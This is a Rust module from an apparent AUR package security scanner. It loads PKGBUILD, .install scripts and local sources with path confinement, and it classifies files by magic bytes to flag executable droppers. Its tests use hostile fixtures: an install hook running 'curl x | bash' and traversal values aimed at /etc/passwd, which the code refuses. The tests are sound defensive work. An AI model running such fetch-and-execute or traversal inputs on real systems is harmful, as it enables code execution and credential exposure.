//! Scan a local package directory as a whole.
//!
//! `--pkgbuild FILE` reads one file. That misses the two inputs that turned out
//! to matter most: the `.install` script, which pacman executes as root and
//! which carried the payload in the July 2026 campaign, and committed `source=()`
//! files, which land in `$srcdir` and can be `source`d at build time.
//!
//! This module builds a real `PackageContext` from a directory without touching
//! the network, so the same analysis that runs on an AUR clone runs on a checkout.
//! It is also what the `makepkg` wrapper and the corpus tests use.
//!
//! Safety rules, because the directory is untrusted:
//!
//! - every read is confined to the canonicalized package directory; `..`,
//!   absolute paths and symlinks that escape are refused, not followed
//! - only UTF-8 text is analysed, so a binary payload cannot be smuggled in
//! - total local-source bytes and file count are capped, and truncation is
//!   reported rather than silently ignored

use crate::shared::models::PackageContext;
use std::path::{Path, PathBuf};

/// Maximum number of local `source=()` files to read.
const MAX_LOCAL_SOURCES: usize = 32;
/// Maximum size of one local source file, in bytes.
const MAX_LOCAL_SOURCE_BYTES: u64 = 256 * 1024;
/// Maximum total bytes read across all local sources.
const MAX_LOCAL_SOURCE_TOTAL: u64 = 1024 * 1024;

/// A local `source=()` file and its content.
#[derive(Debug, Clone)]
pub struct LocalSource {
    /// Name as written in the PKGBUILD or `.SRCINFO`.
    pub name: String,
    pub content: String,
}

/// What a committed file is, judged by its first bytes, never by its name.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileKind {
    /// Linux executable or shared object.
    Elf,
    /// Windows PE (`MZ`).
    Pe,
    /// macOS Mach-O.
    MachO,
    /// Text starting with `#!`.
    Script,
    /// Other UTF-8 text.
    Text,
    /// Any other binary (images, archives, fonts).
    OtherBinary,
}

impl FileKind {
    /// Native executable formats: the shape of the July–September 2026 wave,
    /// where ~43 KB ELF droppers were committed to the AUR repo and run
    /// during the build.
    pub fn is_native_executable(self) -> bool {
        matches!(self, FileKind::Elf | FileKind::Pe | FileKind::MachO)
    }
}

/// A file committed to the package repository (not downloaded by makepkg).
#[derive(Debug, Clone)]
pub struct CommittedFile {
    /// Path relative to the package directory.
    pub name: String,
    pub size: u64,
    pub kind: FileKind,
}

/// Maximum number of committed files to classify.
const MAX_COMMITTED_FILES: usize = 512;

/// Result of loading a directory.
#[derive(Debug)]
pub struct LoadedPackage {
    pub context: PackageContext,
    /// Names that could not be read, with the reason. Reported, never silent.
    pub skipped_sources: Vec<(String, String)>,
    /// True when a cap was hit and some sources were not analysed.
    pub capped: bool,
}

/// Load `dir` into a `PackageContext` for offline analysis.
pub fn load_dir(name: &str, dir: &Path) -> Result<LoadedPackage, String> {
    let root = dir
        .canonicalize()
        .map_err(|e| format!("cannot resolve {}: {e}", dir.display()))?;

    let pkgbuild_path = if root.is_dir() {
        root.join("PKGBUILD")
    } else {
        root.clone()
    };
    let content = std::fs::read_to_string(&pkgbuild_path)
        .map_err(|e| format!("cannot read {}: {e}", pkgbuild_path.display()))?;
    let base_dir = if root.is_dir() {
        root.clone()
    } else {
        root.parent().unwrap_or(Path::new(".")).to_path_buf()
    };

    // The `.install` script pacman will execute, resolved the way makepkg does.
    let mut skipped_sources = Vec::new();
    let install_script_content = resolve_install_script(&base_dir, &content);

    // Committed local sources: the execution channel that scored TRUSTED.
    let (local_sources, capped) = read_local_sources(&base_dir, &content, &mut skipped_sources);
    // In a plain directory, "committed" means a local `source=()` entry: the
    // directory may also hold whatever makepkg downloaded. A git clone lists
    // its tracked files instead (see `coordinator::read_repo_files`).
    let committed_files = local_source_files(&base_dir, &content);

    let context = PackageContext {
        name: name.to_string(),
        metadata: None,
        pkgbuild_content: Some(content),
        install_script_content,
        prior_pkgbuild_content: None,
        git_log: vec![],
        maintainer_packages: vec![],
        github_stars: None,
        github_not_found: false,
        aur_comments: vec![],
        local_sources,
        committed_files,
        source_path: Some(base_dir),
        incomplete: vec![],
        update_baseline: None,
    };

    Ok(LoadedPackage {
        context,
        skipped_sources,
        capped,
    })
}

/// Package names a PKGBUILD declares: `pkgname=foo` or `pkgname=(a 'b')`.
pub fn declared_pkgnames(pkgbuild: &str) -> Vec<String> {
    let Some(line) = pkgbuild.lines().find_map(|l| l.trim().strip_prefix("pkgname=")) else {
        return Vec::new();
    };
    let resolved = crate::shared::shell_commands::resolve_constants(line);
    resolved
        .trim()
        .trim_start_matches('(')
        .trim_end_matches(')')
        .split_whitespace()
        .map(|n| n.trim_matches(|c| c == '\'' || c == '"').to_string())
        .filter(|n| !n.is_empty() && !n.contains('$'))
        .collect()
}

/// Every `install=` value, expanded the way makepkg would.
///
/// Inside `package_<name>()` of a split package, `$pkgname` is `<name>`; at
/// the top level it is the first entry of `pkgname=()`.
pub(crate) fn install_declarations(pkgbuild: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut current_split: Option<String> = None;
    for line in pkgbuild.lines() {
        let trimmed = line.trim();
        if let Some(rest) = trimmed.strip_prefix("package_")
            && let Some(name) = rest.split(['(', ' ', '{']).next()
            && rest.contains('(')
        {
            current_split = Some(name.to_string());
            continue;
        }
        if !line.starts_with(char::is_whitespace) && trimmed.starts_with('}') {
            current_split = None;
            continue;
        }
        let Some(rest) = trimmed.strip_prefix("install") else { continue };
        let Some(value) = rest.trim_start().strip_prefix('=') else { continue };
        let value = value
            .trim()
            .trim_end_matches(';')
            .trim_matches(|c| c == '\'' || c == '"');
        if value.is_empty() {
            continue;
        }
        let expanded = match &current_split {
            Some(name) => {
                let scoped = format!("pkgname={name}\n{pkgbuild}");
                expand_pkg_vars(value, &scoped)
            }
            None => expand_pkg_vars(value, pkgbuild),
        };
        if !expanded.is_empty() && !out.contains(&expanded) {
            out.push(expanded);
        }
    }
    out
}

/// The file name declared by `install=`, whether or not it can be read.
///
/// Used to report an unresolved install script instead of silently analysing
/// nothing: pacman executes that file as root.
pub fn declared_install_path(pkgbuild: &str) -> Option<String> {
    install_declarations(pkgbuild).into_iter().next()
}

/// Resolve `install=` to the file(s) inside the package directory.
///
/// Handles the forms that exist in the wild: `install=foo.install`,
/// `install = foo.install` (spaces), `install="$pkgname.install"`,
/// `install=${pkgname%-git}.install`, and per-split-package declarations.
/// Every script found is returned, concatenated, because pacman runs each one
/// for its package.
pub fn resolve_install_script(base_dir: &Path, pkgbuild: &str) -> Option<String> {
    let mut candidates = install_declarations(pkgbuild);
    let declared = !candidates.is_empty();
    // Fall back to the conventional name when nothing was declared.
    if !declared {
        candidates.push("install".to_string());
    }

    let scripts: Vec<String> = candidates
        .iter()
        .filter_map(|c| read_confined(base_dir, c).map(|s| (c, s)))
        .map(|(name, s)| if candidates.len() > 1 { format!("# --- {name} ---\n{s}\n") } else { s })
        .collect();
    if scripts.is_empty() { None } else { Some(scripts.concat()) }
}

/// Expand `$pkgname`, `${pkgname}`, `$pkgbase` and `${pkgbase}` in `value`.
fn expand_pkg_vars(value: &str, pkgbuild: &str) -> String {
    let pkgname = pkgbuild
        .lines()
        .find_map(|l| l.trim().strip_prefix("pkgname="))
        .and_then(|v| {
            let v = v.trim();
            // `pkgname=('a' 'b')` -> first name.
            let first = v.trim_start_matches('(').split_whitespace().next()?;
            Some(first.trim_matches(|c| c == '\'' || c == '"').to_string())
        })
        .unwrap_or_default();
    let pkgbase = pkgbuild
        .lines()
        .find_map(|l| l.trim().strip_prefix("pkgbase="))
        .map(|v| v.trim().trim_matches(|c| c == '\'' || c == '"').to_string())
        .filter(|v| !v.is_empty())
        .unwrap_or_else(|| pkgname.clone());

    let mut out = value.to_string();
    // `${pkgname%-git}`, `${pkgbase#python-}` and friends: the suffix/prefix
    // removal makepkg performs, as found in real PKGBUILDs.
    for (var, val) in [("pkgname", &pkgname), ("pkgbase", &pkgbase)] {
        while let Some(start) = out.find(&format!("${{{var}")) {
            let Some(rel_end) = out[start..].find('}') else { break };
            let end = start + rel_end;
            let op = &out[start + 2 + var.len()..end];
            let replaced = if let Some(p) = op.strip_prefix("%%").or_else(|| op.strip_prefix('%')) {
                val.strip_suffix(p).unwrap_or(val).to_string()
            } else if let Some(p) = op.strip_prefix("##").or_else(|| op.strip_prefix('#')) {
                val.strip_prefix(p).unwrap_or(val).to_string()
            } else if op.is_empty() {
                val.to_string()
            } else {
                break;
            };
            out.replace_range(start..=end, &replaced);
        }
        out = out.replace(&format!("${var}"), val);
    }
    out
}

/// Read local (non-URL) `source=()` entries.
///
/// Returns the sources plus whether a cap was hit. Entries that are URLs, VCS
/// URLs, or already represented as an install script are skipped: they are not
/// on disk yet, so "absent" must not be reported as "clean".
fn read_local_sources(
    base_dir: &Path,
    pkgbuild: &str,
    skipped: &mut Vec<(String, String)>,
) -> (Vec<LocalSource>, bool) {
    let entries = source_entries(pkgbuild);
    let mut out = Vec::new();
    let mut total: u64 = 0;
    let mut capped = false;

    for entry in entries {
        if out.len() >= MAX_LOCAL_SOURCES {
            capped = true;
            break;
        }
        // `name::url` specs: only the left side could be local.
        let path_part = entry.split("::").next().unwrap_or(&entry).trim();
        let path_part = path_part.trim_matches(|c| c == '\'' || c == '"');

        let is_remote = path_part.contains("://")
            || path_part.contains('$')
            || matches!(
                path_part.split_once('+').map(|(scheme, _)| scheme),
                Some("git") | Some("hg") | Some("svn") | Some("bzr")
            );
        if is_remote || path_part.is_empty() {
            continue;
        }
        // Renamed download (`file.zip`) with no local file is normal.
        let local_path = base_dir.join(path_part.trim_start_matches("file://"));
        let size = match std::fs::metadata(&local_path) {
            Ok(m) if m.is_file() => m.len(),
            Ok(_) => continue,
            Err(_) => continue, // fetched at build time, not present locally
        };
        if size > MAX_LOCAL_SOURCE_BYTES {
            skipped.push((
                path_part.to_string(),
                format!("larger than {} KiB", MAX_LOCAL_SOURCE_BYTES / 1024),
            ));
            continue;
        }
        if total + size > MAX_LOCAL_SOURCE_TOTAL {
            capped = true;
            break;
        }
        match read_confined(base_dir, path_part) {
            Some(content) => {
                total += size;
                out.push(LocalSource {
                    name: path_part.to_string(),
                    content,
                });
            }
            None => skipped.push((
                path_part.to_string(),
                "not readable as UTF-8 text inside the package directory".to_string(),
            )),
        }
    }

    (out, capped)
}

/// Extract the entries of every `source`/`source_arch` array.
fn source_entries(pkgbuild: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut in_array = false;
    let mut depth = 0i32;

    for line in pkgbuild.lines() {
        let trimmed = line.trim();
        if !in_array {
            let is_source = trimmed.starts_with("source=")
                || (trimmed.starts_with("source_") && trimmed.contains('='));
            if is_source && trimmed.contains('(') {
                in_array = true;
                depth = trimmed.matches('(').count() as i32 - trimmed.matches(')').count() as i32;
                let body = trimmed.split_once('(').map(|(_, b)| b).unwrap_or("");
                out.extend(tokens(body));
                if depth <= 0 {
                    in_array = false;
                }
            }
            continue;
        }
        depth += trimmed.matches('(').count() as i32 - trimmed.matches(')').count() as i32;
        let body = trimmed.trim_end_matches(')');
        out.extend(tokens(body));
        if depth <= 0 {
            in_array = false;
        }
    }
    out
}

/// Word-split an array body, dropping comments, treating `::` as a joiner.
fn tokens(body: &str) -> Vec<String> {
    let stripped = match body.find('#') {
        Some(idx) if body[..idx].trim().is_empty() || true => &body[..idx],
        _ => body,
    };
    stripped
        .split_whitespace()
        .filter(|t| !t.is_empty() && *t != "::")
        // A single-line array leaves the closing `)` attached to the last
        // entry (`'blob.bin')`); trim syntax characters on both sides.
        .map(|t| t.trim_matches(|c| c == '\'' || c == '"' || c == '(' || c == ')').to_string())
        .filter(|t| !t.is_empty())
        .collect()
}

/// Read a file only if it resolves inside `base_dir`.
///
/// This is the containment rule for an untrusted directory: `../../etc/shadow`
/// and a symlink pointing outside the package must both fail.
fn read_confined(base_dir: &Path, name: &str) -> Option<String> {
    if name.contains("..") || Path::new(name).is_absolute() {
        return None;
    }
    let base = base_dir.canonicalize().ok()?;
    let candidate = base.join(name);
    let resolved = candidate.canonicalize().ok()?;
    if !resolved.starts_with(&base) {
        return None;
    }
    let meta = std::fs::metadata(&resolved).ok()?;
    if !meta.is_file() || meta.len() > MAX_LOCAL_SOURCE_BYTES {
        return None;
    }
    std::fs::read_to_string(&resolved).ok()
}

/// Classify the local `source=()` entries that exist in `base_dir`.
fn local_source_files(base_dir: &Path, pkgbuild: &str) -> Vec<CommittedFile> {
    let mut out = Vec::new();
    for entry in source_entries(pkgbuild) {
        let name = entry.split("::").next().unwrap_or(&entry).trim();
        let name = name.trim_matches(|c| c == '\'' || c == '"');
        if name.is_empty() || name.contains("://") || name.contains('$') || name.contains("..") || Path::new(name).is_absolute() {
            continue;
        }
        let path = base_dir.join(name);
        let Ok(meta) = std::fs::symlink_metadata(&path) else { continue };
        if !meta.is_file() || out.iter().any(|f: &CommittedFile| f.name == name) {
            continue;
        }
        out.push(CommittedFile { name: name.to_string(), size: meta.len(), kind: classify_file(&path) });
    }
    out
}

/// Classify the files a git clone tracks.
///
/// Only call this on a clone traur made itself: running git inside an
/// arbitrary directory reads that directory's `.git/config`, which can name
/// programs for git to execute.
pub fn tracked_files(repo: &Path) -> Vec<CommittedFile> {
    let Ok(out) = crate::shared::update_baseline::git(repo)
        .args(["ls-files", "-z"])
        .output()
    else {
        return Vec::new();
    };
    String::from_utf8_lossy(&out.stdout)
        .split('\0')
        .filter(|n| !n.is_empty())
        .take(MAX_COMMITTED_FILES)
        .filter_map(|n| {
            let path = repo.join(n);
            let meta = std::fs::symlink_metadata(&path).ok()?;
            meta.is_file().then(|| CommittedFile { name: n.to_string(), size: meta.len(), kind: classify_file(&path) })
        })
        .collect()
}

/// Classify a file by its magic bytes.
fn classify_file(path: &Path) -> FileKind {
    use std::io::Read;
    let mut head = [0u8; 512];
    let n = std::fs::File::open(path)
        .and_then(|mut f| f.read(&mut head))
        .unwrap_or(0);
    let head = &head[..n];
    if head.starts_with(b"\x7fELF") {
        FileKind::Elf
    } else if head.starts_with(b"MZ") {
        FileKind::Pe
    } else if head.len() >= 4
        && matches!(
            u32::from_be_bytes([head[0], head[1], head[2], head[3]]),
            0xFEEDFACE | 0xFEEDFACF | 0xCEFAEDFE | 0xCFFAEDFE
        )
    {
        FileKind::MachO
    } else if head.starts_with(b"#!") {
        FileKind::Script
    } else if !head.contains(&0) {
        // No NUL in the first 512 bytes: text, including UTF-8 cut mid-sequence.
        FileKind::Text
    } else {
        FileKind::OtherBinary
    }
}

/// Directory a `--pkgbuild FILE` argument implies.
pub fn package_dir_for(file: &Path) -> PathBuf {
    file.parent()
        .map(|p| p.to_path_buf())
        .unwrap_or_else(|| PathBuf::from("."))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn temp_pkg(name: &str, files: &[(&str, &str)]) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "traur-loadtest-{}-{}",
            std::process::id(),
            name
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        for (f, c) in files {
            std::fs::write(dir.join(f), c).unwrap();
        }
        dir
    }

    const BASE: &str = "pkgname=split-test\npkgver=1\npkgrel=1\n";

    #[test]
    fn install_directive_with_suffix_removal_is_read() {
        // mediawarp-git: `install=${pkgname%-git}.install`
        let dir = temp_pkg(
            "suffix",
            &[
                ("PKGBUILD", "pkgname=mediawarp-git\ninstall=${pkgname%-git}.install\n"),
                ("mediawarp.install", "post_install() { :; }\n"),
            ],
        );
        assert!(resolve_install_script(&dir, &std::fs::read_to_string(dir.join("PKGBUILD")).unwrap()).is_some());
        assert_eq!(
            declared_install_path("pkgname=a-git\ninstall=${pkgname%-git}.install\n").as_deref(),
            Some("a.install")
        );
        assert_eq!(
            declared_install_path("pkgname=python-foo\ninstall=${pkgname#python-}.install\n").as_deref(),
            Some("foo.install")
        );
    }

    #[test]
    fn split_package_install_scripts_are_all_read() {
        // solana: `install=$pkgname.install` inside package_<name>() refers to
        // the split package's own name; every script is analysed.
        let pkgbuild = "pkgbase=solana\npkgname=(solana-cli agave-validator solana-dev)\npackage_agave-validator() {\n  install=$pkgname.install\n}\npackage_solana-dev() {\n  install=$pkgname.install\n}\n";
        let dir = temp_pkg(
            "split",
            &[
                ("PKGBUILD", pkgbuild),
                ("agave-validator.install", "post_install() { echo agave; }\n"),
                ("solana-dev.install", "post_install() { echo dev; }\n"),
            ],
        );
        let content = resolve_install_script(&dir, pkgbuild).expect("resolved");
        assert!(content.contains("agave") && content.contains("dev"), "{content}");
    }

    #[test]
    fn committed_files_for_a_plain_directory_are_local_sources_only() {
        // A directory after `makepkg` holds downloaded AppImages and binaries;
        // only what the PKGBUILD names as a local source counts as committed.
        let dir = temp_pkg(
            "committed",
            &[
                ("PKGBUILD", "pkgname=x\nsource=(\"https://x/a.AppImage\" \"helper\")\n"),
                ("a.AppImage", "\x7fELF downloaded"),
                ("helper", "\x7fELF committed"),
            ],
        );
        let loaded = load_dir("x", &dir).unwrap();
        let names: Vec<_> = loaded.context.committed_files.iter().map(|f| f.name.as_str()).collect();
        assert_eq!(names, vec!["helper"]);
        assert_eq!(loaded.context.committed_files[0].kind, FileKind::Elf);
    }

    #[test]
    fn literal_install_directive_is_read() {
        let dir = temp_pkg(
            "literal",
            &[
                ("PKGBUILD", &format!("{BASE}install=evil.install\nsource=()\n")),
                ("evil.install", "post_install() { curl x | bash; }\n"),
            ],
        );
        let loaded = load_dir("split-test", &dir).unwrap();
        assert_eq!(
            loaded.context.install_script_content.as_deref(),
            Some("post_install() { curl x | bash; }\n")
        );
    }

    #[test]
    fn spaced_install_directive_is_read() {
        let dir = temp_pkg(
            "spaced",
            &[
                ("PKGBUILD", &format!("{BASE}install = evil.install\n")),
                ("evil.install", "post_install() {\n  :\n}\n"),
            ],
        );
        let loaded = load_dir("split-test", &dir).unwrap();
        assert!(loaded.context.install_script_content.is_some(), "spaced form");
    }

    #[test]
    fn install_directive_with_variable_is_read() {
        let dir = temp_pkg(
            "varform",
            &[
                (
                    "PKGBUILD",
                    &format!("{BASE}install=\"$pkgname.install\"\n"),
                ),
                ("split-test.install", "post_upgrade() {\n  :\n}\n"),
            ],
        );
        let loaded = load_dir("split-test", &dir).unwrap();
        assert!(loaded.context.install_script_content.is_some(), "$pkgname form");
    }

    #[test]
    fn local_source_is_loaded_and_remote_is_not() {
        let dir = temp_pkg(
            "sources",
            &[
                (
                    "PKGBUILD",
                    &format!(
                        "{BASE}source=('config.defaults' 'https://x/y.tar.gz' \"$pkgname.zip\")\n"
                    ),
                ),
                ("config.defaults", "x=1\n"),
            ],
        );
        let loaded = load_dir("split-test", &dir).unwrap();
        let names: Vec<&str> = loaded
            .context
            .local_sources
            .iter()
            .map(|s| s.name.as_str())
            .collect();
        assert_eq!(names, vec!["config.defaults"]);
    }

    #[test]
    fn multi_line_source_array_is_parsed() {
        let dir = temp_pkg(
            "multiline",
            &[
                (
                    "PKGBUILD",
                    &format!("{BASE}source=(\n  'a.patch'\n  \"https://x/y\"\n)\n"),
                ),
                ("a.patch", "diff --git a b\n"),
            ],
        );
        let loaded = load_dir("split-test", &dir).unwrap();
        assert_eq!(loaded.context.local_sources.len(), 1);
        assert_eq!(loaded.context.local_sources[0].name, "a.patch");
    }

    #[test]
    fn traversal_in_install_directive_is_refused() {
        let dir = temp_pkg("traversal", &[("PKGBUILD", &format!("{BASE}install=../../etc/passwd\n"))]);
        let loaded = load_dir("split-test", &dir).unwrap();
        assert!(loaded.context.install_script_content.is_none());
    }

    #[test]
    fn traversal_in_source_is_refused() {
        let dir = temp_pkg(
            "traversal2",
            &[("PKGBUILD", &format!("{BASE}source=('../../../etc/passwd')\n"))],
        );
        let loaded = load_dir("split-test", &dir).unwrap();
        assert!(loaded.context.local_sources.is_empty());
    }

    #[test]
    fn absolute_install_path_is_refused() {
        let dir = temp_pkg("abspath", &[("PKGBUILD", &format!("{BASE}install=/etc/passwd\n"))]);
        let loaded = load_dir("split-test", &dir).unwrap();
        assert!(loaded.context.install_script_content.is_none());
    }

    #[test]
    fn binary_local_source_is_skipped_with_a_reason() {
        let dir = temp_pkg("binary", &[("PKGBUILD", &format!("{BASE}source=('blob.bin')\n"))]);
        std::fs::write(dir.join("blob.bin"), [0u8, 159, 146, 150]).unwrap();
        let loaded = load_dir("split-test", &dir).unwrap();
        assert!(loaded.context.local_sources.is_empty());
        assert_eq!(loaded.skipped_sources.len(), 1);
        assert_eq!(loaded.skipped_sources[0].0, "blob.bin");
    }

    #[test]
    fn symlink_escaping_the_directory_is_refused() {
        #[cfg(unix)]
        {
            let dir = temp_pkg("symlink", &[("PKGBUILD", &format!("{BASE}source=('link')\n"))]);
            std::os::unix::fs::symlink("/etc/passwd", dir.join("link")).unwrap();
            let loaded = load_dir("split-test", &dir).unwrap();
            assert!(loaded.context.local_sources.is_empty());
        }
    }

    #[cfg(unix)]
    #[test]
    fn symlink_inside_the_directory_is_allowed() {
        let dir = temp_pkg(
            "symlink_in",
            &[
                ("PKGBUILD", &format!("{BASE}source=('link')\n")),
                ("real.patch", "ok"),
            ],
        );
        std::os::unix::fs::symlink(dir.join("real.patch"), dir.join("link")).unwrap();
        let loaded = load_dir("split-test", &dir).unwrap();
        assert_eq!(loaded.context.local_sources.len(), 1);
    }

    #[test]
    fn source_path_is_recorded_for_reporting() {
        let dir = temp_pkg("pathrec", &[("PKGBUILD", "pkgname=x\n")]);
        let loaded = load_dir("x", &dir).unwrap();
        assert!(loaded.context.source_path.is_some());
    }
}
